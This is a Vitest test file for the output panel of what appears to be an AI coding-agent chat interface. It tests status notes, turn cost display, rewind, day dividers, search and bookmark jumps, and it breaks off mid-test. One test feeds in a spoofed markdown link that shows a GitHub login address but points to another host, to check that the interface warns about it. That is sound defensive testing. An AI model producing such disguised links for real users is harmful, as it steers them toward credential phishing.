import { describe, it, expect, beforeAll, beforeEach, afterEach, onTestFinished, vi } from 'vitest';
import '@testing-library/jest-dom/vitest';
import { render, cleanup, fireEvent, screen, within } from '@testing-library/svelte';
import { tick } from 'svelte';

// The default export is a factory in this environment; build a real
// sanitizer on jsdom's window rather than stubbing it out.
vi.mock('dompurify', async () => {
  const actual = await vi.importActual<{ default: (w: Window) => unknown }>('dompurify');
  return { default: actual.default(window) };
});

// Counted, to see an edit's diff isn't worked out again; otherwise the real one.
vi.mock('diff', async (importOriginal) => {
  const actual = await importOriginal<typeof import('diff')>();
  return { ...actual, createPatch: vi.fn(actual.createPatch) };
});
import { createPatch } from 'diff';
import { mockGroveBench } from '../__mocks__/setup.js';
import OutputPanel from './OutputPanel.svelte';
import { messageStore, type ChatMessage } from '../stores/messages.svelte.js';
import { store } from '../stores/sessions.svelte.js';
import { settingsStore } from '../stores/settings.svelte.js';
import { arrivalScene } from '../stores/arrivalScene.svelte.js';
import { bookmarkStore } from '../stores/bookmarks.svelte.js';
import { usageStore } from '../stores/usage.svelte.js';
import { threadCommentStore } from '../stores/threadComments.svelte.js';
import type { Bookmark } from '../../shared/types.js';

const SID = 'panel-session';

beforeEach(() => {
  messageStore.messagesBySession = { [SID]: [] };
  messageStore.paginationBySession = {};
  // The pane these run without says when the history is in.
  messageStore.historyLoaded = { [SID]: true };
  // A view mode a test set (Focus hides status lines) would carry into the next.
  messageStore.viewModeBySession = {};
  // Nor a running turn: events a test ingests (a user_message, say) leave its
  // thread running, and Summary draws a running turn differently. CI runs
  // the tests in a random order (--sequence.shuffle).
  messageStore.isRunning = {};
  messageStore.activityBySession = {};
  messageStore.streamingText = {};
  messageStore.streamingThinking = {};
  store.sessions = [];
  // jsdom's focus() collapses the selection onto the focused element (the
  // Ctrl+F test focuses the search box) and leaves it there, and addRange()
  // does nothing while a range exists. Start every test with none.
  window.getSelection()?.removeAllRanges();
});

afterEach(() => cleanup());

/** jsdom has no layout. Lays the chat out with each row (a message, a fold
 *  of notes or the gap a jump left) drawn `rowHeight` tall, one under
 *  another, in a scroller 500px tall, and returns it. A Summary turn is as
 *  tall as the messages drawn in it. With no scroll anchoring, as Chromium
 *  at the very top. */
function layOut(container: HTMLElement, rowHeight = 100): HTMLElement {
  const el = container.querySelector<HTMLElement>('.overflow-y-auto')!;
  const inTurn = (turn: Element) =>
    [...turn.querySelectorAll<HTMLElement>('[data-msg-id]')].filter((node) => !node.parentElement?.closest('[data-msg-id]'));
  const rows = () => [...el.children].flatMap((child) => {
    if (!(child instanceof HTMLElement)) return [];
    if (child.dataset.turnRow !== undefined) return inTurn(child);
    return child.matches('[data-msg-id], details[data-notes], [data-gap]') ? [child] : [];
  });
  Object.defineProperty(el, 'scrollHeight', { configurable: true, get: () => rows().length * rowHeight });
  Object.defineProperty(el, 'clientHeight', { configurable: true, value: 500 });
  vi.spyOn(Element.prototype, 'getBoundingClientRect').mockImplementation(function (this: Element) {
    const all = rows();
    let i = this === el ? -1 : all.indexOf(this as HTMLElement);
    let span = 1;
    // A turn: from its first row to its last.
    const held = i < 0 && this !== el ? all.map((r, k) => (this.contains(r) ? k : -1)).filter((k) => k >= 0) : [];
    if (held.length) { i = held[0]; span = held.length; }
    // In a closed fold: where it would be open, as Chromium says.
    const fold = i < 0 ? this.closest<HTMLElement>('details[data-notes]') : null;
    if (fold) i = all.indexOf(fold) + 1 + [...fold.querySelectorAll('[data-msg-id]')].indexOf(this);
    const top = i < 0 ? 0 : i * rowHeight - el.scrollTop;
    const height = this === el ? 500 : rowHeight * span;
    return { top, bottom: top + height, left: 0, right: 0, width: 0, height, x: 0, y: top, toJSON: () => ({}) };
  });
  // At its end, where a thread opens: a scroll from there is one up.
  el.scrollTop = Math.max(0, el.scrollHeight - 500);
  el.dispatchEvent(new Event('scroll'));
  return el;
}

async function pressCtrlF() {
  window.dispatchEvent(new KeyboardEvent('keydown', { key: 'f', ctrlKey: true, bubbles: true }));
  await tick();
}

describe('OutputPanel — status messages', () => {
  it('shows a warning-level status as a note, and a plain one without', () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'system', id: 's1', text: 'Connecting...' },
        { kind: 'system', id: 's2', text: 'Runs without a sandbox', level: 'warning' },
      ],
    };
    const { getByRole, getByText } = render(OutputPanel, { sessionId: SID });

    expect(getByRole('note')).toHaveTextContent('Runs without a sandbox');
    expect(getByText('Connecting...').closest('[role="note"]')).toBeNull();
  });
});

describe("OutputPanel: a turn's end", () => {
  const done: ChatMessage = { kind: 'result', id: 'r1', subtype: 'success', isError: false, totalCostUsd: 0, durationMs: 800 };
  const failed: ChatMessage = { ...done, id: 'r2', subtype: 'error_during_execution', isError: true, errors: ['Tool crashed'] };

  beforeEach(() => {
    store.activeSessionId = SID;
    // An API key, whose turns show what they cost.
    usageStore.byProvider = { [usageStore.providerFor(SID)]: { available: false, windows: [], fetchedAt: Date.now() } };
  });
  afterEach(() => {
    messageStore.setViewMode(SID, 'detailed');
    usageStore.reset();
  });

  it('shows "done" with its cost and time in Detailed', () => {
    messageStore.setViewMode(SID, 'detailed');
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, done] };
    const { getByText } = render(OutputPanel, { sessionId: SID });
    expect(getByText(/done/)).toHaveTextContent('$0.0000');
    expect(getByText(/done/)).toHaveTextContent('0.8s');
  });

  it('leaves the cost out in Detailed on a plan, and asks whether it is one', async () => {
    const refresh = vi.spyOn(usageStore, 'refresh').mockResolvedValue();
    const providerId = usageStore.providerFor(SID);
    usageStore.reset();
    messageStore.setViewMode(SID, 'detailed');
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, { ...done, totalCostUsd: 1.5 }] };
    try {
      const { getByText } = render(OutputPanel, { sessionId: SID });
      await tick();
      // Not shown before it's known, or it would come and go on a plan.
      expect(getByText(/done/)).not.toHaveTextContent('$');
      expect(refresh).toHaveBeenCalledWith(SID);

      usageStore.byProvider[providerId] = { available: false, windows: [], fetchedAt: Date.now() };
      await tick();
      expect(getByText(/done/)).toHaveTextContent('$1.5000');

      usageStore.byProvider[providerId] = { available: true, plan: 'max', windows: [], fetchedAt: Date.now() };
      await tick();
      expect(getByText(/done/)).toHaveTextContent('0.8s');
      expect(getByText(/done/)).not.toHaveTextContent('$');
    } finally {
      usageStore.reset();
      refresh.mockRestore();
    }
  });

  it("puts a turn's time and cost on its summary line in Summary", async () => {
    messageStore.setViewMode(SID, 'summary');
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, { ...done, totalCostUsd: 0.41, durationMs: 192_000 }] };
    const { container, queryByText } = render(OutputPanel, { sessionId: SID });
    // No steps, so the line is text rather than a button that opens them.
    const turn = container.querySelector('[data-turn="u1"]')!;
    expect(turn).toHaveTextContent('Worked 3m 12s $0.41');
    expect(queryByText(/done/)).toBeNull();

    // The agent carried on with it once a background task finished.
    messageStore.messagesBySession[SID] = [...messageStore.messagesBySession[SID], { ...done, id: 'r3', totalCostUsd: 0.05, durationMs: 4000 }];
    await tick();
    expect(turn).toHaveTextContent('Worked 3m 16s $0.46');
  });

  it('hides a turn that went fine in Focus', () => {
    messageStore.setViewMode(SID, 'focus');
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, done] };
    const { queryByText } = render(OutputPanel, { sessionId: SID });
    expect(queryByText(/done/)).toBeNull();
    expect(queryByText(/\$0\.0000/)).toBeNull();
  });

  it('keeps a turn that ended with errors in Focus, without its cost and time', () => {
    messageStore.setViewMode(SID, 'focus');
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'Fix it' }, failed] };
    const { getByText, queryByText } = render(OutputPanel, { sessionId: SID });
    expect(getByText(/completed with errors/)).toBeInTheDocument();
    expect(getByText('Tool crashed')).toBeInTheDocument();
    expect(queryByText(/\$0\.0000/)).toBeNull();
    expect(queryByText(/0\.8s/)).toBeNull();
  });
});

describe('OutputPanel — rewind from a user message', () => {
  it('offers Rewind on user messages that have a checkpoint and opens the dialog on that message', async () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'user', id: 'u1', text: 'first prompt', uuid: 'uuid-1' },
        { kind: 'text', id: 't1', text: 'reply', uuid: 'a1' },
        { kind: 'user', id: 'u2', text: 'second prompt', uuid: 'uuid-2' },
      ],
    };
    const openSpy = vi.spyOn(messageStore, 'openRewindDialog');
    const { getAllByRole } = render(OutputPanel, { sessionId: SID });

    const buttons = getAllByRole('button', { name: 'Rewind to this message' });
    expect(buttons).toHaveLength(2);

    buttons[1].click();
    expect(openSpy).toHaveBeenCalledWith(SID, 'uuid-2');
    expect(messageStore.rewindDialogOpen[SID]).toBe(true);
    expect(messageStore.getRewindDialogTarget(SID)).toBe('uuid-2');
    openSpy.mockRestore();
    messageStore.closeRewindDialog(SID);
  });

  it('does not offer Rewind on a user message without a checkpoint', () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'user', id: 'u1', text: 'no checkpoint yet' }],
    };
    const { queryByRole } = render(OutputPanel, { sessionId: SID });
    expect(queryByRole('button', { name: 'Rewind to this message' })).toBeNull();
  });
});

describe('OutputPanel: day dividers', () => {
  const at = (day: number, hour: number, minute = 0) => new Date(2026, 9, day, hour, minute).getTime();
  /** The prompt a divider sits above: the next row's, or in Summary the
   *  first message of the turn card under it. */
  const promptBelow = (divider: Element) => {
    const next = divider.nextElementSibling;
    return next?.getAttribute('data-msg-id') ?? next?.querySelector('[data-msg-id]')?.getAttribute('data-msg-id');
  };

  it('marks the first prompt of each day, passing over prompts with no time', () => {
    vi.useFakeTimers({ toFake: ['Date'], now: at(22, 12) });
    try {
      store.activeSessionId = SID;
      messageStore.messagesBySession = {
        [SID]: [
          { kind: 'user', id: 'u0', text: 'from before times were kept' },
          { kind: 'user', id: 'u1', text: 'first', sentAt: at(21, 9) },
          { kind: 'text', id: 't1', text: 'reply', uuid: 'a1' },
          { kind: 'user', id: 'u2', text: 'same day', sentAt: at(21, 17) },
          { kind: 'user', id: 'u3', text: 'next day', sentAt: at(22, 8) },
        ],
      };
      const { getAllByRole } = render(OutputPanel, { sessionId: SID });

      const dividers = getAllByRole('separator');
      expect(dividers.map((d) => d.textContent?.trim())).toEqual(['Yesterday', 'Today']);
      // Each sits just above its day's first prompt.
      expect(promptBelow(dividers[0])).toBe('u1');
      expect(promptBelow(dividers[1])).toBe('u3');
    } finally {
      vi.useRealTimers();
    }
  });

  it.each([
    ['summary', 'u2'],
    ['detailed', 's1'],
  ] as const)('marks a day whose first message was sent into a turn under way, in %s', (mode, below) => {
    vi.useFakeTimers({ toFake: ['Date'], now: at(22, 12) });
    try {
      store.activeSessionId = SID;
      messageStore.setViewMode(SID, mode);
      messageStore.messagesBySession = {
        [SID]: [
          { kind: 'user', id: 'u1', text: 'overnight', sentAt: at(21, 23) },
          { kind: 'user', id: 's1', text: 'and this', sentAt: at(22, 0, 10), steer: true },
          { kind: 'text', id: 't1', text: 'reply', uuid: 'a1' },
          { kind: 'user', id: 'u2', text: 'next', sentAt: at(22, 8) },
        ],
      };
      const { getAllByRole } = render(OutputPanel, { sessionId: SID });

      const dividers = getAllByRole('separator');
      expect(dividers.map((d) => d.textContent?.trim())).toEqual(['Yesterday', 'Today']);
      expect(promptBelow(dividers[1])).toBe(below);
    } finally {
      vi.useRealTimers();
    }
  });

  it('marks the first prompt drawn when its day began above the messages drawn', async () => {
    vi.useFakeTimers({ toFake: ['Date'], now: at(22, 12) });
    try {
      store.activeSessionId = SID;
      // 60 messages: the day's first prompt is the oldest, and only the newest 50 draw
      // (Summary would draw the turn they start in whole).
      messageStore.setViewMode(SID, 'detailed');
      const replies = Array.from({ length: 58 }, (_, i) => ({ kind: 'text' as const, id: `t${i}`, text: `reply ${i}`, uuid: `a${i}` }));
      messageStore.messagesBySession = {
        [SID]: [
          { kind: 'user', id: 'u1', text: 'morning', sentAt: at(22, 8) },
          ...replies.slice(0, 54),
          { kind: 'user', id: 'u2', text: 'later', sentAt: at(22, 11) },
          ...replies.slice(54),
        ],
      };
      const { container, getAllByRole, getByRole } = render(OutputPanel, { sessionId: SID });
      await vi.waitFor(() => expect(container.querySelectorAll('[data-msg-id]')).toHaveLength(50));

      let dividers = getAllByRole('separator');
      expect(dividers).toHaveLength(1);
      expect(dividers[0]).toHaveTextContent('Today');
      expect(promptBelow(dividers[0])).toBe('u2');

      // Loading the older messages moves it up to the day's first prompt.
      await fireEvent.click(getByRole('button', { name: /Load 10 older messages/ }));
      dividers = getAllByRole('separator');
      expect(dividers).toHaveLength(1);
      expect(promptBelow(dividers[0])).toBe('u1');
    } finally {
      vi.useRealTimers();
    }
  });

  it('moves Today on to Yesterday at midnight', async () => {
    vi.useFakeTimers({ toFake: ['Date', 'setInterval', 'clearInterval'], now: at(22, 23, 59) });
    try {
      store.activeSessionId = SID;
      messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'late', sentAt: at(22, 23, 30) }] };
      const { getByRole } = render(OutputPanel, { sessionId: SID });
      expect(getByRole('separator')).toHaveTextContent('Today');

      vi.advanceTimersByTime(60_000);
      await tick();
      expect(getByRole('separator')).toHaveTextContent('Yesterday');
    } finally {
      vi.useRealTimers();
    }
  });
});

describe('OutputPanel: git identity notice', () => {
  it('shows the notice with its commands in the conversation', () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'git_identity_missing', id: 'g1' }] };
    const { getByRole } = render(OutputPanel, { sessionId: SID });
    expect(getByRole('note')).toHaveTextContent('git config --global user.email');
  });
});

describe('OutputPanel: sign-in failure', () => {
  it('links to the Agents settings under a sign-in error, and only there', async () => {
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [
      { kind: 'error', id: 'e1', text: 'Claude couldn\'t sign in.', auth: true },
      { kind: 'error', id: 'e2', text: 'Something else broke' },
    ] };
    const { getAllByRole } = render(OutputPanel, { sessionId: SID });
    const links = getAllByRole('button', { name: 'Open Settings → Agents' });
    expect(links).toHaveLength(1);
    await fireEvent.click(links[0]);
    expect(settingsStore.panelOpen).toBe(true);
    expect(settingsStore.requestedSection).toBe('agents');
    settingsStore.panelOpen = false;
    settingsStore.requestedSection = null;
  });
});

describe('OutputPanel — Ctrl+F search gating (fix C)', () => {
  it('opens search when this pane is the active session', async () => {
    store.activeSessionId = SID;
    const { queryByPlaceholderText } = render(OutputPanel, { sessionId: SID });

    expect(queryByPlaceholderText('Search full history...')).toBeNull();
    await pressCtrlF();
    expect(queryByPlaceholderText('Search full history...')).toBeInTheDocument();
  });

  it('ignores Ctrl+F when a different session is active', async () => {
    // This pane is mounted (hidden) but another session is active.
    store.activeSessionId = 'some-other-session';
    const { queryByPlaceholderText } = render(OutputPanel, { sessionId: SID });

    await pressCtrlF();
    expect(queryByPlaceholderText('Search full history...')).toBeNull();
  });

  it('leaves Ctrl+F to a diff or a page beside it while the keyboard is there, or on its tab', async () => {
    store.activeSessionId = SID;
    const panel = document.createElement('div');
    panel.dataset.find = '';
    panel.innerHTML = '<button></button>';
    const dock = document.createElement('div');
    dock.dataset.dock = 'work';
    const tab = document.createElement('button');
    dock.append(tab, panel);
    document.body.append(dock);
    const { queryByPlaceholderText } = render(OutputPanel, { sessionId: SID });
    try {
      panel.querySelector('button')!.focus();
      await pressCtrlF();
      expect(queryByPlaceholderText('Search full history...')).toBeNull();
      tab.focus();
      await pressCtrlF();
      expect(queryByPlaceholderText('Search full history...')).toBeNull();
    } finally {
      dock.remove();
    }
    await pressCtrlF();
    expect(queryByPlaceholderText('Search full history...')).toBeInTheDocument();
  });

  it('ignores Ctrl+F while another tab of this conversation is showing', async () => {
    store.activeSessionId = SID;
    messageStore.setActiveTab(SID, 'changes');
    const { queryByPlaceholderText } = render(OutputPanel, { sessionId: SID });

    await pressCtrlF();
    messageStore.setActiveTab(SID, 'activity');
    await tick();

    expect(queryByPlaceholderText('Search full history...')).toBeNull();
  });
});

describe('OutputPanel — bookmark jumps', () => {
  afterEach(() => {
    vi.restoreAllMocks();
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    messageStore.pendingJumpBySession = {};
  });

  it('still makes a jump asked for while an earlier one is paging in history', async () => {
    Element.prototype.scrollIntoView = vi.fn();
    store.activeSessionId = SID;
    messageStore.messagesBySession = {
      [SID]: [
        { kind: 'text', id: 'm1', text: 'deep', uuid: 'a1' },
        { kind: 'text', id: 'm2', text: 'recent', uuid: 'a2' },
      ],
    };
    let finishPaging!: () => void;
    vi.spyOn(messageStore, 'loadOlderUntil').mockImplementation((_sid: string, eventIndex: number) =>
      eventIndex === 1 ? new Promise<void>((r) => { finishPaging = r; }) : Promise.resolve());
    const find = vi.spyOn(messageStore, 'findMessageForEvent').mockImplementation(async (_sid, ei) => (ei === 1 ? 'm1' : 'm2'));
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 1, uuid: null, bookmarkId: 'A' });
    await tick();
    messageStore.requestJump(SID, { eventIndex: 40, uuid: null, bookmarkId: 'B' });
    await tick();
    finishPaging();

    await vi.waitFor(() => expect(find).toHaveBeenCalledWith(SID, 40));
    await vi.waitFor(() => expect(messageStore.pendingJumpBySession[SID]).toBeUndefined());
  });

  it('goes to the question a call asks, in the view as it was', async () => {
    const scrolledTo: (string | undefined)[] = [];
    Element.prototype.scrollIntoView = function (this: HTMLElement) { scrolledTo.push(this.dataset.msgId); };
    const session = 'jump-to-question';
    store.activeSessionId = session;
    messageStore.setHistoryLoaded(session, true);
    messageStore.setViewMode(session, 'focus');
    const question = { toolName: 'AskUserQuestion', toolInput: { questions: [{ question: 'Which?', options: [] }] }, toolUseId: 'q', toolCategory: 'question' as const };
    messageStore.replayEvents(session, [
      { type: 'user_message', text: 'ask me', uuid: 'u' },
      { type: 'assistant_tool_use', ...question, uuid: 'c' },
      { type: 'permission_request', ...question, requestId: 'r' },
    ]);
    render(OutputPanel, { sessionId: session });

    messageStore.requestJump(session, { eventIndex: 1, uuid: null, bookmarkId: '' });

    const asked = messageStore.getMessages(session).find((m) => m.kind === 'question')!.id;
    await vi.waitFor(() => expect(scrolledTo).toContain(asked));
    expect(messageStore.getViewMode(session)).toBe('focus');
    messageStore.destroySession(session);
  });

  it.each([
    ['goes to the reply', ['the answer']],
    ['goes to neither of two replies', ['the answer', 'more of it']],
  ])('%s for a bookmark with the place of the thinking that has its uuid', async (_what, replies) => {
    const scrolledTo: (string | undefined)[] = [];
    Element.prototype.scrollIntoView = function (this: HTMLElement) { scrolledTo.push(this.dataset.msgId); };
    const session = `shared-uuid-${replies.length}`;
    store.activeSessionId = session;
    messageStore.setHistoryLoaded(session, true);
    messageStore.setViewMode(session, 'focus');
    messageStore.replayEvents(session, [
      { type: 'user_message', text: 'ask', uuid: 'u' },
      { type: 'thinking', thinking: 'let me see', uuid: 'both' },
      ...replies.map((text) => ({ type: 'assistant_text' as const, text, uuid: 'both' })),
    ]);
    mockGroveBench.findEventIndexByUuid.mockResolvedValue(1);
    render(OutputPanel, { sessionId: session });

    messageStore.requestJump(session, { eventIndex: 1, uuid: 'both', bookmarkId: '' });

    await vi.waitFor(() => expect(messageStore.pendingJumpBySession[session]).toBeUndefined());
    if (replies.length === 1) {
      const reply = messageStore.getMessages(session).find((m) => m.kind === 'text')!.id;
      await vi.waitFor(() => expect(scrolledTo).toContain(reply));
    } else {
      expect(await screen.findByText("Couldn't find this message in the thread")).toBeInTheDocument();
      expect(scrolledTo).toEqual([]);
    }
    expect(messageStore.getViewMode(session)).toBe('focus');
    mockGroveBench.findEventIndexByUuid.mockReset().mockResolvedValue(null);
    messageStore.destroySession(session);
  });

  it('draws only around a message far back and the newest ones, and the rest when asked', async () => {
    const scrolledTo: (string | undefined)[] = [];
    Element.prototype.scrollIntoView = function (this: HTMLElement) { scrolledTo.push(this.dataset.msgId); };
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'detailed');
    messageStore.messagesBySession = { [SID]: Array.from({ length: 400 }, (_, i) => ({ kind: 'text', id: `m${i}`, text: `reply ${i}`, uuid: `a${i}` })) };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockImplementation(async (_sid, at) => `m${at}`);
    const { container } = render(OutputPanel, { sessionId: SID });
    const drawn = () => [...container.querySelectorAll<HTMLElement>('[data-msg-id]')].map((el) => Number(el.dataset.msgId!.slice(1)));
    const range = (from: number, to: number) => Array.from({ length: to - from }, (_, i) => from + i);

    messageStore.requestJump(SID, { eventIndex: 100, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(scrolledTo).toEqual(['m100']));
    expect(drawn()).toEqual([...range(100, 150), ...range(350, 400)]);

    await fireEvent.click(screen.getByRole('button', { name: /Load 50 newer messages/ }));
    expect(drawn()).toEqual([...range(100, 200), ...range(350, 400)]);

    // One left out of it, then back to the newest.
    messageStore.requestJump(SID, { eventIndex: 250, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(scrolledTo).toEqual(['m100', 'm250']));
    expect(drawn()).toEqual([...range(250, 300), ...range(350, 400)]);
    await fireEvent.click(screen.getByRole('button', { name: /Load 50 newer messages/ }));
    expect(drawn()).toEqual(range(250, 400));
    messageStore.requestJump(SID, { eventIndex: 10, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(scrolledTo).toHaveLength(3));
    await fireEvent.click(screen.getByRole('button', { name: /Bottom/ }));
    expect(drawn()).toEqual(range(350, 400));
  });

  it('waits for the thread to be open again when the user switches away mid-jump', async () => {
    Element.prototype.scrollIntoView = vi.fn();
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'summary');
    messageStore.messagesBySession = { [SID]: [{ kind: 'text', id: 'm1', text: 'recent', uuid: 'a1' }] };
    let finishPaging!: () => void;
    const paging = vi.spyOn(messageStore, 'loadOlderUntil').mockImplementationOnce(() => new Promise<void>((r) => { finishPaging = r; }));
    paging.mockResolvedValue();
    // The target is paged in while the user is away.
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m0');
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: 'A' });
    await tick();
    store.activeSessionId = 'another';
    messageStore.messagesBySession = { [SID]: [{ kind: 'text', id: 'm0', text: 'deep', uuid: 'a0' }, { kind: 'text', id: 'm1', text: 'recent', uuid: 'a1' }] };
    finishPaging();
    await vi.waitFor(() => expect(paging).toHaveBeenCalledTimes(1));
    await new Promise((r) => setTimeout(r, 0));

    // Not looked for in the chat as it stood: no fallback view, no fallback text.
    expect(messageStore.getViewMode(SID)).toBe('summary');
    expect(messageStore.pendingJumpBySession[SID]).toBeDefined();

    store.activeSessionId = SID;
    await vi.waitFor(() => expect(messageStore.pendingJumpBySession[SID]).toBeUndefined());
    // The scroll is a frame after the jump is done.
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    expect(messageStore.getViewMode(SID)).toBe('summary');
    messageStore.viewModeBySession = {};
  });
});

describe('OutputPanel: a jump that goes nowhere', () => {
  const GONE = 'This message is no longer in the thread';
  const NOT_FOUND = "Couldn't find this message in the thread";
  const bookmark = (over: Partial<Bookmark>): Bookmark => ({
    id: 'b', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: null, eventIndex: null,
    selectedText: 'the saved words', createdAt: 0, ...over,
  });

  beforeEach(() => {
    Element.prototype.scrollIntoView = vi.fn();
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'text', id: 'm1', text: 'another message', uuid: 'a1' }] };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
  });
  afterEach(() => {
    vi.restoreAllMocks();
    mockGroveBench.findEventIndexByUuid.mockReset().mockResolvedValue(null);
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    messageStore.pendingJumpBySession = {};
    bookmarkStore.list = [];
  });

  const noJumpLeft = () => vi.waitFor(() => expect(messageStore.pendingJumpBySession[SID]).toBeUndefined());

  it('says so for a search hit, which has no saved text to show', async () => {
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue(null);
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 4, uuid: null, bookmarkId: '' });

    expect(await screen.findByText(NOT_FOUND)).toBeInTheDocument();
    await noJumpLeft();
    await fireEvent.click(screen.getByRole('button', { name: 'Dismiss' }));
    expect(screen.queryByText(NOT_FOUND)).toBeNull();
  });

  it('says so for a result of the search in the thread', async () => {
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue(null);
    mockGroveBench.searchEventHistory.mockResolvedValue([{ eventIndex: 4, kind: 'user', snippet: 'turned away' }]);
    render(OutputPanel, { sessionId: SID });
    await fireEvent.keyDown(window, { key: 'f', ctrlKey: true });
    await fireEvent.input(await screen.findByPlaceholderText('Search full history...'), { target: { value: 'turned' } });

    await fireEvent.click(await screen.findByRole('option'));

    expect(await screen.findByText(NOT_FOUND)).toBeInTheDocument();
    mockGroveBench.searchEventHistory.mockReset().mockResolvedValue([]);
  });

  it('goes to no other message that now has the place of a bookmark cut from the thread', async () => {
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m1');
    bookmarkStore.list = [bookmark({ messageUuid: 'cut', eventIndex: 4 })];
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 4, uuid: 'cut', bookmarkId: 'b' });

    expect(await screen.findByText(GONE)).toBeInTheDocument();
    expect(screen.getByText('the saved words')).toBeInTheDocument();
    expect(Element.prototype.scrollIntoView).not.toHaveBeenCalled();
  });

  it("doesn't say a message is gone that the history still has", async () => {
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue(null);
    mockGroveBench.findEventIndexByUuid.mockResolvedValue(4);
    bookmarkStore.list = [bookmark({ messageUuid: 'kept', eventIndex: 4 })];
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 4, uuid: 'kept', bookmarkId: 'b' });

    expect(await screen.findByText(NOT_FOUND)).toBeInTheDocument();
    expect(screen.getByText('the saved words')).toBeInTheDocument();
    expect(screen.queryByText(GONE)).toBeNull();
  });

  it("says the history couldn't be read, and waits for nothing", async () => {
    vi.spyOn(console, 'error').mockImplementation(() => {});
    vi.mocked(messageStore.loadOlderUntil).mockRejectedValue(new Error('disk error'));
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 4, uuid: null, bookmarkId: '' });

    expect(await screen.findByText("Couldn't load the thread's history to find this message")).toBeInTheDocument();
    await noJumpLeft();
  });

  it('waits for the history before it looks, and says nothing meanwhile', async () => {
    const find = vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m1');
    // As a pane opens: not said yet, then loading.
    messageStore.historyLoaded = {};
    render(OutputPanel, { sessionId: SID });
    messageStore.requestJump(SID, { eventIndex: 4, uuid: null, bookmarkId: '' });
    await tick();
    messageStore.setHistoryLoaded(SID, false);
    await tick();
    expect(find).not.toHaveBeenCalled();
    expect(messageStore.pendingJumpBySession[SID]).toBeDefined();

    messageStore.setHistoryLoaded(SID, true);

    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    await noJumpLeft();
  });

  it('goes to no other message that now has the place of a bookmark with no uuid', async () => {
    messageStore.messagesBySession = { [SID]: [{ kind: 'error', id: 'e1', text: 'another error' }] };
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('e1');
    bookmarkStore.list = [bookmark({ eventIndex: 4 })];
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: 4, uuid: null, bookmarkId: 'b' });

    expect(await screen.findByText(GONE)).toBeInTheDocument();
    expect(screen.getByText('the saved words')).toBeInTheDocument();
    expect(Element.prototype.scrollIntoView).not.toHaveBeenCalled();
    await noJumpLeft();
  });

  it('shows its text and its links', async () => {
    store.activeSessionId = SID;
    bookmarkStore.list = [{
      id: 'gone', sessionId: SID, repoPath: '/r', sessionLabel: 'x', messageUuid: 'u-gone', eventIndex: null,
      selectedText: 'Read the setup guide', createdAt: 0,
      links: [{ kind: 'web', href: 'https://docs.example.dev/setup', text: 'setup guide' }],
    }];
    render(OutputPanel, { sessionId: SID });

    messageStore.requestJump(SID, { eventIndex: null, uuid: 'u-gone', bookmarkId: 'gone' });

    expect(await screen.findByText('Read the setup guide')).toBeInTheDocument();
    expect(screen.getByText(GONE)).toBeInTheDocument();
    expect(screen.getByRole('list', { name: 'Links in this bookmark' })).toHaveTextContent('setup guide');
  });
});

describe('OutputPanel — live reply', () => {
  afterEach(() => { messageStore.streamingText = {}; });

  it('draws the live reply only while its conversation is showing', async () => {
    store.activeSessionId = 'another';
    messageStore.streamingText = { [SID]: 'Half a **reply**' };
    const { container } = render(OutputPanel, { sessionId: SID });
    expect(container.querySelector('.markdown-content')).toBeNull();

    store.activeSessionId = SID;
    await tick();

    expect(container.querySelector('.markdown-content strong')).toHaveTextContent('reply');
  });

  it('goes on asking about a link once the reply is done, with the keyboard where it was', async () => {
    const text = 'Sign in at [https://github.com/login](https://x.example/login)';
    store.activeSessionId = SID;
    messageStore.streamingText = { [SID]: text };
    render(OutputPanel, { sessionId: SID });
    await fireEvent.click(screen.getByRole('link'));
    const cancel = screen.getByRole('button', { name: 'Cancel' });
    expect(cancel).toHaveFocus();

    messageStore.ingestEvent(SID, { type: 'assistant_text', text, uuid: 'done' } as never);
    messageStore.streamingText = {};
    await tick();
    expect(screen.getByRole('alert')).toHaveTextContent('This link goes to https://x.example/login');
